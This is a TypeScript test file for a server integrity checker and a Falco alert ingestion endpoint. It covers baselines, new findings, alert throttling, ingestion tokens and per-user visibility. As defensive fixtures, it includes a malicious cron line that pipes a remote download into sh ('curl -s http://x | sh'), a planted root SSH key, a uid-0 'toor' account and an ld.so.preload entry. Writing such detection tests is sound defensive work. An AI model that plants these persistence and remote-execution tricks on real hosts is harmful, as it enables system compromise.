import { Hono } from 'hono'
import { afterEach, describe, expect, it } from 'vitest'
import { readFalcoBody, storeFalcoAlerts } from './falco'
import { acceptFindings, integrityMessage, recordIntegrity, resetBaseline } from './integrity'
import { integrityRoutes } from './routes/integrity'
import { openTestDatabase, testDialects } from './testdb'
import type { Env } from './types'

/** A minion's return as the job history keeps it: cmd.run's stdout, JSON-encoded. */
const ret = (rows: Array<[string, string, string?]>) => JSON.stringify(JSON.stringify(rows.map(([check_id, item, detail = '']) => ({ check_id, item, detail }))))

const BASE: Array<[string, string, string?]> = [
  ['accounts', 'root', 'uid 0, /bin/bash'],
  ['accounts', 'deploy', 'uid 1000, /bin/bash'],
  ['ssh-keys', 'deploy ssh-ed25519 …q3L8vN2pXw7RkT0m', '/home/deploy/.ssh/authorized_keys'],
  ['ports', 'tcp/22 sshd', '0.0.0.0 /usr/sbin/sshd'],
  ['logins', 'deploy from 10.0.9.4', 'last 2026-11-10 07:42:10 UTC'],
]

describe('Falco alerts as posted', () => {
  const now = new Date('2026-12-13T10:00:00Z')
  it('reads one alert, an array, or one per line, and skips what is not an alert', () => {
    const one = { time: '2026-12-13T09:59:58.1Z', rule: 'Terminal shell in container', priority: 'Notice', output: 'A shell was spawned', hostname: 'web-01', output_fields: { 'proc.name': 'bash' }, tags: ['container', 'shell'], source: 'syscall' }
    const [a] = readFalcoBody(JSON.stringify(one), now)
    expect(a).toMatchObject({ rule: 'Terminal shell in container', priority: 'notice', hostname: 'web-01', source: 'syscall', at: new Date('2026-12-13T09:59:58.1Z') })
    expect(JSON.parse(a.fields!)).toEqual({ 'proc.name': 'bash' })
    expect(readFalcoBody(JSON.stringify([one, { ...one, priority: 'Critical' }]), now).map((x) => x.priority)).toEqual(['notice', 'critical'])
    expect(readFalcoBody(`${JSON.stringify(one)}\nnot json\n${JSON.stringify({ ...one, priority: 'Info' })}`, now).map((x) => x.priority)).toEqual(['notice', 'informational'])
    expect(readFalcoBody(JSON.stringify({ rule: 'x', priority: 'loud' }), now)).toEqual([])
    // a clock far off: when it came in instead
    expect(readFalcoBody(JSON.stringify({ ...one, time: '2020-01-01T00:00:00Z' }), now)[0].at).toEqual(now)
  })
})

describe.each(testDialects)('integrity check (%s)', (dialect) => {
  let close: (() => Promise<unknown>) | null = null
  afterEach(async () => {
    await close?.()
    close = null
  })

  async function open() {
    const opened = await openTestDatabase(dialect)
    close = opened.close
    return opened
  }

  it('takes a baseline, then reports what is new, keeps it after it is gone, and forgets what the baseline lost', async () => {
    const { db, schema } = await open()
    const t0 = new Date('2026-12-01T00:00:00Z')
    const first = await recordIntegrity(db, schema, [{ minion: 'web-01', ret: ret([...BASE, ['suid-tmp', '/tmp/.x/sh', 'owned by root']]) }, { minion: 'web-02', ret: JSON.stringify('/bin/sh: 1: osqueryi: not found') }], 'j1', 3, t0)
    // the baseline is quiet; an indicator is a finding from the start
    expect(first).toMatchObject({ checked: 1, baselined: 1, found: 1, high: 1, missing: 1, noreturn: 1 })
    expect(first.findings).toEqual([{ minion: 'web-01', check: 'suid-tmp', item: '/tmp/.x/sh', detail: 'owned by root' }])

    const t1 = new Date('2026-12-02T00:00:00Z')
    const second = await recordIntegrity(
      db,
      schema,
      [{ minion: 'web-01', ret: ret([...BASE.filter(([c]) => c !== 'ports' && c !== 'logins'), ['ssh-keys', 'root ssh-rsa …Hh4kP9sW2xQe7uJ0', '/root/.ssh/authorized_keys'], ['cron', '/var/spool/cron/crontabs/root: curl -s http://x | sh', '*/5 * * * *']]) }],
      'j2',
      1,
      t1,
    )
    expect(second).toMatchObject({ checked: 1, baselined: 0, found: 2, high: 2, findingMinions: 1 })
    expect(second.examples).toEqual(['web-01: New authorized SSH key: root ssh-rsa …Hh4kP9sW2xQe7uJ0', 'web-01: New cron job: /var/spool/cron/crontabs/root: curl -s http://x | sh'])

    const items = await db.select().from(schema.integrityItem)
    const state = Object.fromEntries(items.map((i) => [`${i.check}:${i.item}`, [i.state, i.goneAt?.toISOString() ?? null]]))
    // the port left the baseline; the login stays (wtmp rotates); the suid binary is gone but kept as evidence
    expect(state['ports:tcp/22 sshd']).toBeUndefined()
    expect(state['logins:deploy from 10.0.9.4']).toEqual(['baseline', null])
    expect(state['suid-tmp:/tmp/.x/sh']).toEqual(['new', t1.toISOString()])
    expect(state['cron:/var/spool/cron/crontabs/root: curl -s http://x | sh']).toEqual(['new', null])

    // the port coming back is new now
    const third = await recordIntegrity(db, schema, [{ minion: 'web-01', ret: ret([...BASE]) }], 'j3', 1, new Date('2026-12-03T00:00:00Z'))
    expect(third.findings.map((f) => f.check)).toEqual(['ports'])

    // accepting: what's gone goes, the rest stays accepted and isn't reported again
    const newOnes = (await db.select().from(schema.integrityItem)).filter((i) => i.state === 'new')
    const accepted = await acceptFindings(db, schema, 'pam', { minion: 'web-01' })
    expect(accepted).toHaveLength(newOnes.length)
    const left = await db.select().from(schema.integrityItem)
    expect(left.filter((i) => i.state === 'accepted').map((i) => i.check).sort()).toEqual(['ports'])
    expect(left.some((i) => i.state === 'new')).toBe(false)
    const fourth = await recordIntegrity(db, schema, [{ minion: 'web-01', ret: ret([...BASE]) }], 'j4', 1, new Date('2026-12-04T00:00:00Z'))
    expect(fourth.found).toBe(0)

    // a reset takes a new baseline on the next check
    await resetBaseline(db, schema, 'web-01')
    const fifth = await recordIntegrity(db, schema, [{ minion: 'web-01', ret: ret([...BASE, ['cron', '/etc/crontab: backup', '0 2 * * *']]) }], 'j5', 1, new Date('2026-12-05T00:00:00Z'))
    expect(fifth).toMatchObject({ baselined: 1, found: 0 })

    expect(integrityMessage('Integrity', '*', second)).toMatchObject({ title: 'Integrity check "Integrity": 2 new findings on 1 minion', severity: 'error', path: '/integrity' })
    expect(integrityMessage('Integrity', '*', fourth)).toMatchObject({ title: 'Integrity check "Integrity": nothing new on 1 minion', severity: 'info' })
  })

  it('stores Falco alerts by minion, and notifies once per rule and minion in 15 minutes', async () => {
    const { db, schema } = await open()
    await db.insert(schema.minion).values([{ id: 'web-01.example.com', grains: JSON.stringify({ host: 'web-01', fqdn: 'web-01.example.com' }) }, { id: 'db-01' }])
    const now = new Date('2026-12-13T10:00:00Z')
    const alert = (hostname: string, rule: string, priority: string) => readFalcoBody(JSON.stringify({ time: now.toISOString(), hostname, rule, priority, output: `${rule} on ${hostname}` }), now)[0]
    const opts = { keep: 'notice', notify: 'warning' } as const
    const a = await storeFalcoAlerts(db, schema, [alert('web-01', 'Read sensitive file untrusted', 'Warning'), alert('web-01', 'Read sensitive file untrusted', 'Warning'), alert('db-01', 'Terminal shell in container', 'Notice'), alert('db-01', 'Debugging', 'Debug')], opts, now)
    expect(a.stored).toBe(3)
    expect(a.messages.map((m) => m.title)).toEqual(['Falco on web-01.example.com: Read sensitive file untrusted'])
    const b = await storeFalcoAlerts(db, schema, [alert('web-01', 'Read sensitive file untrusted', 'Critical'), alert('stray-host', 'Drop and execute new binary in container', 'Critical')], opts, new Date(+now + 16 * 60_000))
    expect(b.messages.map((m) => [m.title, m.severity, m.lines.length])).toEqual([
      ['Falco on web-01.example.com: Read sensitive file untrusted', 'error', 1],
      ['Falco on stray-host: Drop and execute new binary in container', 'error', 1],
    ])
    const rows = await db.select().from(schema.falcoEvent)
    expect(rows.map((r) => [r.minion, r.priority, r.notified])).toEqual([
      ['web-01.example.com', 'warning', true],
      ['web-01.example.com', 'warning', false],
      ['db-01', 'notice', false],
      ['web-01.example.com', 'critical', true],
      ['stray-host', 'critical', true],
    ])
  })

  it('takes Falco posts with the token only, and shows findings and alerts as each user may see them', async () => {
    const { db, schema } = await open()
    const app = new Hono<Env>()
    app.use('*', async (c, next) => {
      const [name, role] = (c.req.header('x-user') ?? '').split(':')
      c.set('user', name ? { id: `u-${name}`, name, username: name, role } : null)
      await next()
    })
    const sent: string[] = []
    const audited: string[] = []
    // vera may see only web-01
    const visibleTo = async (u: { name: string }) => (u.name === 'vera' ? new Set(['web-01']) : null)
    app.route('/api', integrityRoutes({ db, schema, notifier: { emit: async (e, m) => void sent.push(`${e}: ${m.title}`) }, audit: async (r) => void audited.push(r.fun), publicUrl: 'https://shaker.example.com', falco: { keep: 'notice', notify: 'warning' }, visibleTo }))
    const call = async (user: string, method: string, path: string, body?: unknown) => {
      const res = await app.request(`/api${path}`, { method, headers: { 'x-user': user, 'content-type': 'application/json' }, body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body) })
      return { status: res.status, body: (await res.json()) as Record<string, unknown> }
    }

    // no token yet: nothing gets in
    expect((await call('', 'POST', '/ingest/falco/fal_nope', {})).status).toBe(401)
    expect((await call('olga:operator', 'GET', '/falco/setup')).status).toBe(403)
    const setup = await call('pam:admin', 'GET', '/falco/setup')
    const url = String(setup.body.url)
    expect(url).toMatch(/^https:\/\/shaker\.example\.com\/api\/ingest\/falco\/fal_/)
    const path = url.replace('https://shaker.example.com/api', '')
    const post = await call('', 'POST', path, `${JSON.stringify({ rule: 'Write below binary dir', priority: 'Error', output: 'File below a known binary directory opened for writing', hostname: 'web-01' })}\n${JSON.stringify({ rule: 'Write below binary dir', priority: 'Error', output: 'x', hostname: 'web-02' })}`)
    expect(post.body).toEqual({ ok: true, stored: 2 })
    await new Promise((r) => setTimeout(r, 0))
    expect(sent).toEqual(['falco: Falco on web-01: Write below binary dir', 'falco: Falco on web-02: Write below binary dir'])

    // a rotated token shuts the old URL
    const rotated = await call('pam:admin', 'POST', '/falco/token', {})
    expect(rotated.body.url).not.toBe(url)
    expect((await call('', 'POST', path, '{}')).status).toBe(401)

    await recordIntegrity(db, schema, [{ minion: 'web-01', ret: ret([['uid0', 'toor', 'uid 0, /bin/sh']]) }, { minion: 'web-02', ret: ret([['ld-preload', '/etc/ld.so.preload', '24 bytes']]) }], 'j1', 2)
    const all = await call('pam:admin', 'GET', '/integrity')
    expect((all.body.findings as Array<{ minion: string }>).map((f) => f.minion)).toEqual(['web-01', 'web-02'])
    expect(all.body.falco).toMatchObject({ setUp: true, day: 2, minions: 2, urgent: 0 })
    const vera = await call('vera:operator', 'GET', '/integrity')
    expect((vera.body.findings as Array<{ minion: string }>).map((f) => f.minion)).toEqual(['web-01'])
    expect((vera.body.minions as Array<{ minion: string; findings: number }>).map((m) => [m.minion, m.findings])).toEqual([['web-01', 1]])
    expect(((await call('vera:operator', 'GET', '/falco/events')).body.events as Array<{ minion: string }>).map((e) => e.minion)).toEqual(['web-01'])
    expect((await call('vera:operator', 'GET', '/falco/events?minion=web-02')).body.events).toEqual([])
    expect(((await call('vera:operator', 'GET', '/integrity/minions/web-02/items')).body.items as unknown[]).length).toBe(0)

    // only admins accept, and it's audited
    const id = (all.body.findings as Array<{ id: number }>)[0].id
    expect((await call('olga:operator', 'POST', '/integrity/accept', { ids: [id] })).status).toBe(403)
    expect((await call('pam:admin', 'POST', '/integrity/accept', { ids: [id] })).body).toEqual({ accepted: 1 })
    expect((await call('pam:admin', 'POST', '/integrity/minions/web-02/reset', {})).body).toEqual({ ok: true })
    expect(((await call('pam:admin', 'GET', '/integrity')).body.findings as unknown[]).length).toBe(0)
    expect(audited).toEqual(['falco.rotate_token', 'integrity.accept', 'integrity.reset'])
  })
})
